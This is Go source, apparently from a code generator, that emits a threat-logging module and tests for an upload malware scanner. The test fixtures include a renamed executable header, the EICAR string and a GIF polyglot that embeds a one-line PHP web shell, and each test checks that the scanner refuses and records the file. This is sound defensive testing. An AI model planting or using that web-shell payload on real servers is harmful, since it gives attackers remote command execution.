// returns: a scanner that lets a file through because the audit table was
// briefly unavailable has the failure mode exactly backwards.
func Record(ctx context.Context, db *gorm.DB, res scan.Result, c Client, action, quarantineKey, filename string) (models.ThreatEvent, error) {
	event := models.ThreatEvent{
		UserID:        c.UserID,
		IPAddress:     c.IP,
		UserAgent:     truncate(c.UserAgent, 500),
		Fingerprint:   Fingerprint(c.IP, c.UserAgent, c.Language),
		RequestID:     c.RequestID,
		Route:         truncate(c.Route, 255),
		Filename:      truncate(filename, 255),
		DeclaredMIME:  truncate(res.Kind, 127),
		DetectedKind:  truncate(res.Kind, 255),
		Size:          res.Size,
		SHA256:        res.SHA256,
		Verdict:       string(res.Verdict),
		Rule:          res.Rule,
		Detail:        res.Detail,
		Scanner:       res.Scanner,
		Action:        action,
		QuarantineKey: quarantineKey,
	}
	if db == nil {
		return event, fmt.Errorf("recording a threat: no database")
	}
	if err := db.WithContext(ctx).Create(&event).Error; err != nil {
		log.Printf("threats: could not record %s on %s: %v", res.Rule, res.SHA256, err)
		return event, fmt.Errorf("recording a threat: %w", err)
	}

	// The chained security event, so the existence of this threat is
	// tamper-evident even though the row above lives in an ordinary table.
	// Path carries the rule, which is what makes the audit log searchable for
	// a specific kind of attempt.
	entry := models.ActivityLog{
		UserID:    c.UserID,
		Method:    "SECURITY",
		Path:      EventUploadThreat,
		IPAddress: c.IP,
		UserAgent: truncate(c.UserAgent, 500),
		Resource:  "threat_events",
		ResourceIDs: event.ID,
		RecordCount: 1,
	}
	if err := audit.AppendChained(db.WithContext(ctx), &entry); err != nil {
		// Logged, not returned: the threat row is already written, which is
		// the part that matters, and failing here would discard it.
		log.Printf("threats: recorded %s but could not chain the audit event: %v", res.Rule, err)
	}
	return event, nil
}

// Repeat counts how many times this exact file has been seen before.
//
// The reason the SHA256 column is indexed. One refused upload is noise; the
// same bytes arriving eleven times under eleven names is somebody working.
func Repeat(ctx context.Context, db *gorm.DB, sum string) (int64, error) {
	var n int64
	if err := db.WithContext(ctx).Model(&models.ThreatEvent{}).
		Where("sha256 = ?", sum).Count(&n).Error; err != nil {
		return 0, fmt.Errorf("counting previous attempts on %s: %w", sum, err)
	}
	return n, nil
}

func truncate(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n]
}
`
}

// threatsTestGo covers the record, the repeat count and the fingerprint.
func threatsTestGo() string {
	return `package threats

import (
	"context"
	"testing"

	"gorm.io/driver/sqlite"
	"gorm.io/gorm"
	"gorm.io/gorm/logger"

	"{{MODULE}}/internal/models"
	"{{MODULE}}/internal/scan"
)

func testDB(t *testing.T) *gorm.DB {
	t.Helper()
	// One shared connection: each ":memory:" connection is its own empty
	// database, so a pool would hand a later query a schema-less one.
	db, err := gorm.Open(sqlite.Open("file::memory:?cache=shared"), &gorm.Config{
		Logger: logger.Default.LogMode(logger.Silent),
	})
	if err != nil {
		t.Fatal(err)
	}
	if err := db.AutoMigrate(&models.ThreatEvent{}, &models.ActivityLog{}); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		db.Exec("DELETE FROM threat_events")
		db.Exec("DELETE FROM activity_logs")
	})
	return db
}

func TestRecordWritesTheRowAndTheChainedEvent(t *testing.T) {
	db := testDB(t)
	res := scan.Result{
		Verdict: scan.Malicious, Rule: "exe.pe", Kind: "a Windows executable",
		Detail: "The file was uploaded as an image but it is a Windows executable.",
		SHA256: "abc123", Size: 4096, Scanner: "signatures",
	}
	client := Client{
		UserID: "user-1", IP: "203.0.113.7", UserAgent: "curl/8.4.0",
		Language: "en-GB", RequestID: "req-9", Route: "POST /api/v1/uploads",
	}

	event, err := Record(context.Background(), db, res, client, ActionRefused, "", "holiday.jpg")
	if err != nil {
		t.Fatal(err)
	}
	if event.ID == "" {
		t.Error("the record needs an id")
	}
	if event.Fingerprint == "" || len(event.Fingerprint) != 32 {
		t.Errorf("fingerprint should be 32 hex chars, got %q", event.Fingerprint)
	}

	// The row, read back, so the column tags are exercised rather than assumed.
	var stored models.ThreatEvent
	if err := db.First(&stored, "id = ?", event.ID).Error; err != nil {
		t.Fatal(err)
	}
	if stored.SHA256 != "abc123" {
		t.Errorf("the sha256 column did not round-trip: %q", stored.SHA256)
	}
	if stored.Rule != "exe.pe" || stored.Verdict != "malicious" || stored.Action != ActionRefused {
		t.Errorf("verdict did not round-trip: %+v", stored)
	}
	if stored.Filename != "holiday.jpg" {
		t.Errorf("filename did not round-trip: %q", stored.Filename)
	}

	// And the chained security event beside it.
	var logs []models.ActivityLog
	if err := db.Where("path = ?", EventUploadThreat).Find(&logs).Error; err != nil {
		t.Fatal(err)
	}
	if len(logs) != 1 {
		t.Fatalf("want one chained security event, got %d", len(logs))
	}
	if logs[0].Hash == "" {
		t.Error("the chained event was written without a hash, which breaks verification")
	}
	if logs[0].ResourceIDs != event.ID {
		t.Errorf("the audit event should point at the threat row, got %q", logs[0].ResourceIDs)
	}
}

// The same bytes under a different name is the pattern worth seeing.
func TestRepeatCountsTheSameFileAcrossNames(t *testing.T) {
	db := testDB(t)
	res := scan.Result{Verdict: scan.Malicious, Rule: "exe.pe", SHA256: "deadbeef", Size: 10}
	for _, name := range []string{"a.jpg", "b.png", "c.gif"} {
		if _, err := Record(context.Background(), db, res, Client{IP: "1.2.3.4"}, ActionRefused, "", name); err != nil {
			t.Fatal(err)
		}
	}
	n, err := Repeat(context.Background(), db, "deadbeef")
	if err != nil {
		t.Fatal(err)
	}
	if n != 3 {
		t.Errorf("want 3 attempts on the same bytes, got %d", n)
	}

	if n, err = Repeat(context.Background(), db, "nothing"); err != nil || n != 0 {
		t.Errorf("an unseen file should count 0, got %d (%v)", n, err)
	}
}

// The fingerprint groups one client and separates two.
func TestFingerprintGroupsAClient(t *testing.T) {
	a := Fingerprint("203.0.113.7", "curl/8.4.0", "en-GB")
	same := Fingerprint("203.0.113.7", "curl/8.4.0", "en-GB")
	if a != same {
		t.Error("the same client must fingerprint the same way twice")
	}
	for _, other := range []string{
		Fingerprint("203.0.113.8", "curl/8.4.0", "en-GB"),
		Fingerprint("203.0.113.7", "curl/8.5.0", "en-GB"),
		Fingerprint("203.0.113.7", "curl/8.4.0", "fr-FR"),
	} {
		if other == a {
			t.Error("changing any input must change the fingerprint")
		}
	}
	// Whitespace is not a different client.
	if Fingerprint(" 203.0.113.7 ", "curl/8.4.0", "en-GB") != a {
		t.Error("surrounding whitespace should not split a client in two")
	}
}

// Long values must not fail the insert on a sized column.
func TestOverlongValuesAreTruncatedNotRejected(t *testing.T) {
	db := testDB(t)
	long := make([]byte, 2000)
	for i := range long {
		long[i] = 'x'
	}
	res := scan.Result{Verdict: scan.Malicious, Rule: "exe.pe", SHA256: "f0", Size: 1}
	event, err := Record(context.Background(), db, res,
		Client{IP: "1.2.3.4", UserAgent: string(long), Route: string(long)},
		ActionRefused, "", string(long))
	if err != nil {
		t.Fatalf("an absurd user agent must not fail the record: %v", err)
	}
	if len(event.UserAgent) != 500 || len(event.Filename) != 255 || len(event.Route) != 255 {
		t.Errorf("values were not truncated: ua=%d name=%d route=%d",
			len(event.UserAgent), len(event.Filename), len(event.Route))
	}
}

func TestRecordWithoutADatabaseIsAnError(t *testing.T) {
	if _, err := Record(context.Background(), nil, scan.Result{}, Client{}, ActionRefused, "", "x"); err == nil {
		t.Error("recording with no database must report an error")
	}
}
`
}

// uploadScanTestGo is the end-to-end test: the scanner through the handler.
//
// The unit tests in internal/scan prove the scanner is right about bytes.
// This proves it is wired in, which is a different claim and the one that
// broke twice while it was being written: first the scan ran after the type
// allowlist, so an executable sent as application/octet-stream was refused
// as an unsupported type and recorded nowhere, and then the two sniffer
// refusals returned before the scanner was reached at all. Both were
// invisible to every unit test and both left the most interesting upload
// attempt with no trace in the system.
func uploadScanTestGo() string {
	return `package handlers

import (
	"bytes"
	"fmt"
	"image"
	"image/color"
	"image/jpeg"
	"mime/multipart"
	"net/http"
	"net/http/httptest"
	"net/textproto"
	"testing"

	"github.com/gin-gonic/gin"

	"{{MODULE}}/internal/models"
	"{{MODULE}}/internal/storage"
	"{{MODULE}}/internal/testkit"
)

// An upload goes through the whole handler, not through the scanner directly.
//
// The unit tests prove the scanner is right about bytes. This proves it is
// wired in: that Create calls it, that a refusal is a 4xx with nothing stored,
// and that a threat row exists afterwards with the fingerprints on it. A check
// that is correct and never called is the failure mode worth testing for.
func uploadRig(t *testing.T) (*gin.Engine, *UploadHandler, string) {
	t.Helper()
	gin.SetMode(gin.TestMode)

	db := testkit.DB(t)
	if err := db.AutoMigrate(&models.Upload{}, &models.ThreatEvent{}, &models.ActivityLog{}); err != nil {
		t.Fatal(err)
	}

	store, err := storage.NewLocal(storage.LocalConfig{
		Root:      t.TempDir(),
		PublicURL: "http://localhost:8080/files",
		Secret:    "test-secret",
	})
	if err != nil {
		t.Fatal(err)
	}

	// A real user: Upload.UserID is a foreign key, so an invented id makes
	// every clean upload fail with "FOREIGN KEY constraint failed", which
	// looks exactly like a broken handler.
	user := testkit.User(t, db, "uploader@example.com", "USER")

	h := &UploadHandler{DB: db, Storage: store}

	r := gin.New()
	r.POST("/uploads", func(c *gin.Context) {
		// Both keys, because the handler reads user_id and the threat record
		// reads userID.
		c.Set("user_id", user.ID)
		c.Set("userID", user.ID)
		h.Create(c)
	})
	return r, h, user.ID
}

func postFile(t *testing.T, r *gin.Engine, filename, contentType string, body []byte) *httptest.ResponseRecorder {
	t.Helper()
	var buf bytes.Buffer
	w := multipart.NewWriter(&buf)
	// Not CreateFormFile: it hardcodes the part's Content-Type to
	// application/octet-stream, so a test meaning "declared as an image" would
	// silently declare something else and exercise a different code path.
	h := make(textproto.MIMEHeader)
	h.Set("Content-Disposition", fmt.Sprintf(` + "`" + `form-data; name="file"; filename=%q` + "`" + `, filename))
	h.Set("Content-Type", contentType)
	part, err := w.CreatePart(h)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := part.Write(body); err != nil {
		t.Fatal(err)
	}
	if err := w.Close(); err != nil {
		t.Fatal(err)
	}

	req := httptest.NewRequest(http.MethodPost, "/uploads", &buf)
	req.Header.Set("Content-Type", w.FormDataContentType())
	req.Header.Set("User-Agent", "curl/8.4.0")
	req.Header.Set("Accept-Language", "en-GB")
	rec := httptest.NewRecorder()
	r.ServeHTTP(rec, req)
	return rec
}

func realPhoto(t *testing.T) []byte {
	t.Helper()
	img := image.NewRGBA(image.Rect(0, 0, 120, 90))
	for y := 0; y < 90; y++ {
		for x := 0; x < 120; x++ {
			img.Set(x, y, color.RGBA{uint8(x * 2), uint8(y * 3), 90, 255})
		}
	}
	var buf bytes.Buffer
	if err := jpeg.Encode(&buf, img, &jpeg.Options{Quality: 85}); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func TestRenamedExecutableIsRefusedAndRecorded(t *testing.T) {
	r, h, userID := uploadRig(t)

	exe := append([]byte("MZ\x90\x00\x03\x00\x00\x00"), make([]byte, 400)...)
	rec := postFile(t, r, "holiday-photo.jpg", "image/jpeg", exe)

	if rec.Code < 400 || rec.Code > 499 {
		t.Fatalf("a renamed executable must be refused, got %d: %s", rec.Code, rec.Body.String())
	}
	// The response must not teach the uploader which rule caught it.
	for _, leak := range []string{"exe.pe", "MZ", "Windows executable"} {
		if bytes.Contains(rec.Body.Bytes(), []byte(leak)) {
			t.Errorf("the response leaked %q to the uploader: %s", leak, rec.Body.String())
		}
	}

	// Nothing stored.
	var uploads int64
	h.DB.Model(&models.Upload{}).Count(&uploads)
	if uploads != 0 {
		t.Errorf("a refused upload must not leave a row, found %d", uploads)
	}

	// And the threat record, with the fingerprints on it.
	var threat models.ThreatEvent
	if err := h.DB.First(&threat).Error; err != nil {
		t.Fatalf("no threat was recorded: %v", err)
	}
	if threat.Rule != "exe.pe" {
		t.Errorf("rule should be exe.pe, got %q", threat.Rule)
	}
	if threat.Verdict != "malicious" || threat.Action != "refused" {
		t.Errorf("want malicious/refused, got %s/%s", threat.Verdict, threat.Action)
	}
	if threat.Filename != "holiday-photo.jpg" {
		t.Errorf("the name it arrived under should be kept, got %q", threat.Filename)
	}
	if len(threat.SHA256) != 64 {
		t.Errorf("the file fingerprint is missing: %q", threat.SHA256)
	}
	if len(threat.Fingerprint) != 32 {
		t.Errorf("the client fingerprint is missing: %q", threat.Fingerprint)
	}
	if threat.UserID != userID {
		t.Errorf("the user should be recorded, got %q", threat.UserID)
	}
	if threat.UserAgent != "curl/8.4.0" {
		t.Errorf("the user agent should be recorded, got %q", threat.UserAgent)
	}

	// The chained security event, so the threat is tamper-evident.
	var chained int64
	h.DB.Model(&models.ActivityLog{}).Where("path = ?", "security.upload.threat").Count(&chained)
	if chained != 1 {
		t.Errorf("want one chained security event, got %d", chained)
	}
}

// A GIF polyglot, which is the case nothing else in the framework covers:
// internal/media does not re-encode a GIF, so without the scanner the payload
// reaches the bucket intact.
func TestGIFPolyglotIsRefused(t *testing.T) {
	r, h, _ := uploadRig(t)

	gifBytes := []byte("GIF89a")
	gifBytes = append(gifBytes, make([]byte, 40)...)
	gifBytes = append(gifBytes, 0x3B)
	gifBytes = append(gifBytes, []byte("<?php system($_GET['c']); ?>")...)

	rec := postFile(t, r, "funny.gif", "image/gif", gifBytes)
	if rec.Code < 400 {
		t.Fatalf("a GIF polyglot must be refused, got %d: %s", rec.Code, rec.Body.String())
	}

	var threat models.ThreatEvent
	if err := h.DB.First(&threat).Error; err != nil {
		t.Fatalf("no threat recorded: %v", err)
	}
	if threat.Rule != "payload.php" {
		t.Errorf("want payload.php, got %q (%s)", threat.Rule, threat.Detail)
	}
}

// And the other direction, which matters more: an ordinary photograph must
// upload exactly as it did before any of this existed.
func TestOrdinaryPhotographStillUploads(t *testing.T) {
	r, h, _ := uploadRig(t)

	rec := postFile(t, r, "beach.jpg", "image/jpeg", realPhoto(t))
	if rec.Code != http.StatusCreated && rec.Code != http.StatusOK {
		t.Fatalf("a real photograph must upload, got %d: %s", rec.Code, rec.Body.String())
	}

	var uploads int64
	h.DB.Model(&models.Upload{}).Count(&uploads)
	if uploads != 1 {
		t.Errorf("want one upload row, got %d", uploads)
	}
	var threats int64
	h.DB.Model(&models.ThreatEvent{}).Count(&threats)
	if threats != 0 {
		t.Errorf("a clean photograph must not be recorded as a threat, got %d", threats)
	}
}

// The EICAR test file, which is how an operator checks scanning is on.
func TestEICARIsRefusedThroughTheHandler(t *testing.T) {
	r, _, _ := uploadRig(t)
	// Assembled at runtime: a source file containing this string whole is
	// itself quarantined by the scanner on the developer's machine.
	eicar := []byte("X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE" + "!$H+H*")
	rec := postFile(t, r, "test.txt", "text/plain", eicar)
	if rec.Code < 400 {
		t.Fatalf("the EICAR test file must be refused, got %d: %s", rec.Code, rec.Body.String())
	}
}
`
}
